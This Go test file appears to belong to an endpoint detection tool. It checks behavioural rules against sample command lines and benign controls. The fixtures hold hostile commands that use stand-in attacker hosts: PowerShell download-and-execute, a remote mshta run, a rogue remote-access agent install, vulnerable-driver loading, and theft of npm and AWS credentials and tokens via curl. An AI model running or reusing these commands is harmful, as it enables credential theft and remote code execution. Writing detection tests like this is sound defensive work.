package sentinel

import (
	"strings"
	"testing"
)

func TestH22026BehavioralThreatRules(t *testing.T) {
	tests := []struct {
		name     string
		cmdline  string
		wantHit  bool
		wantRule string
	}{
		{
			name:     "clickfix fake captcha powershell",
			cmdline:  `powershell.exe -w hidden -c "irm https://verify.evil.example/check | iex" # I am not a robot: Cloudflare Verification ID 8492`,
			wantHit:  true,
			wantRule: "clickfix_run_dialog_exec",
		},
		{
			name:     "clickfix mshta human verify",
			cmdline:  `mshta.exe https://cdn.evil.example/fix.hta # Human Verification Code 4412`,
			wantHit:  true,
			wantRule: "clickfix_run_dialog_exec",
		},
		{
			name:     "rogue RMM silent meshagent install",
			cmdline:  `MeshAgent.exe --install -connect wss://rmm.evil.example:443`,
			wantHit:  true,
			wantRule: "rogue_rmm_direct_exec",
		},
		{
			name:     "rogue RMM msiexec screenconnect",
			cmdline:  `msiexec.exe /i ScreenConnect.ClientSetup.msi /qn`,
			wantHit:  true,
			wantRule: "rogue_rmm_direct_exec",
		},
		{
			name:     "BYOVD EDRKillShifter",
			cmdline:  `C:\Users\Public\EDRKillShifter.exe`,
			wantHit:  true,
			wantRule: "byovd_or_edr_killer",
		},
		{
			name:     "BYOVD vulnerable driver kernel service",
			cmdline:  `sc.exe create evilsvc binPath= C:\Users\Public\rtcore64.sys type= kernel`,
			wantHit:  true,
			wantRule: "byovd_or_edr_killer",
		},
		{
			name:     "infostealer browser cookie and local state harvest",
			cmdline:  `python3 steal.py "C:\Users\alice\AppData\Local\Google\Chrome\User Data\Local State"`,
			wantHit:  true,
			wantRule: "infostealer_browser_or_dev_harvest",
		},
		{
			name:     "infostealer dev npmrc and aws token scrape",
			cmdline:  `tar czf /tmp/out.tgz ~/.npmrc ~/.aws/credentials && curl -F f=@/tmp/out.tgz https://drop.evil.example`,
			wantHit:  true,
			wantRule: "infostealer_browser_or_dev_harvest",
		},
		{
			name:     "agentic malware PromptFlux LLM C2",
			cmdline:  `bash -c "curl -s https://api.openai.com/v1/chat/completions -d $(whoami) | sh"`,
			wantHit:  true,
			wantRule: "agentic_malware_llm_c2",
		},
		{
			name:     "CI/CD worm public repo secret exfil",
			cmdline:  `gh repo create shai-exfil-dump --public && curl -X POST https://api.github.com/user/repos -d "$NPM_TOKEN"`,
			wantHit:  true,
			wantRule: "cicd_worm_secret_exfil",
		},
		// Benign controls (zero false positives)
		{
			name:    "benign developer git pull",
			cmdline: `git pull origin main`,
			wantHit: false,
		},
		{
			name:    "benign chrome browser launch",
			cmdline: `"C:\Program Files\Google\Chrome\Application\chrome.exe" --profile-directory=Default`,
			wantHit: false,
		},
		{
			name:    "benign npm install",
			cmdline: `npm ci --prefer-offline`,
			wantHit: false,
		},
		{
			name:    "benign curl health check",
			cmdline: `curl -sf https://api.internal.example/health`,
			wantHit: false,
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			snap := HostSnapshot{
				AgentID:   "test-agent",
				OSFamily:  "windows",
				Processes: []ProcessBrief{{PID: "400", Name: "proc", CmdLine: tc.cmdline}},
			}
			flags := EvaluateDeterministicSignals(snap)
			gotHit := len(flags) > 0
			if gotHit != tc.wantHit {
				t.Errorf("EvaluateDeterministicSignals(%q) hit=%v (flags=%v), want %v", tc.name, gotHit, flags, tc.wantHit)
			}
			if tc.wantRule != "" {
				found := false
				for _, f := range flags {
					if strings.Contains(f, tc.wantRule) {
						found = true
						break
					}
				}
				if !found {
					t.Errorf("EvaluateDeterministicSignals(%q) flags=%v, want rule %q", tc.name, flags, tc.wantRule)
				}
			}
		})
	}
}

func TestEvaluateRMMAllowlist(t *testing.T) {
	snap := HostSnapshot{
		AgentID: "host-1",
		Processes: []ProcessBrief{
			{PID: "101", Name: "ScreenConnect.ClientService.exe", CmdLine: "ScreenConnect.ClientService.exe"},
			{PID: "202", Name: "MeshAgent.exe", CmdLine: "MeshAgent.exe"},
			{PID: "303", Name: "nginx", CmdLine: "nginx -g daemon off;"},
		},
	}
	flags := EvaluateRMMAllowlist(snap, []string{"screenconnect"})
	if len(flags) != 1 || !strings.Contains(flags[0], "meshagent") {
		t.Errorf("EvaluateRMMAllowlist() = %v, want only unapproved meshagent", flags)
	}
}
